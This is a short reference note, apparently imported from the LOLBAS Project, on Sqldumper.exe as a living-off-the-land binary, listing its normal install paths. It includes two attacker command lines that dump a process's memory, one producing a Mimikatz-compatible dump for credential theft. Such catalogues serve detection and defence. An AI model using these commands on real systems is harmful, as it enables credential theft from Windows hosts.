---
title: "Sqldumper.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, dump]
---
# Sqldumper.exe

Debugging utility included with Microsoft SQL.

## How attackers use it
- **Dump** (T1003): Dump process by PID and create a dump file (Appears to create a dump file called SQLDmprXXXX.mdmp).
  `sqldumper.exe 464 0 0x0110`
- **Dump** (T1003.001): 0x01100:40 flag will create a Mimikatz compatible dump file.
  `sqldumper.exe 540 0 0x01100:40`

## Normal locations
- `C:\Program Files\Microsoft SQL Server\90\Shared\SQLDumper.exe`
- `C:\Program Files (x86)\Microsoft Office\root\vfs\ProgramFilesX86\Microsoft Analysis\AS OLEDB\140\SQLDumper.exe`
- `C:\Program Files\Microsoft Power BI Desktop\bin\SqlDumper.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
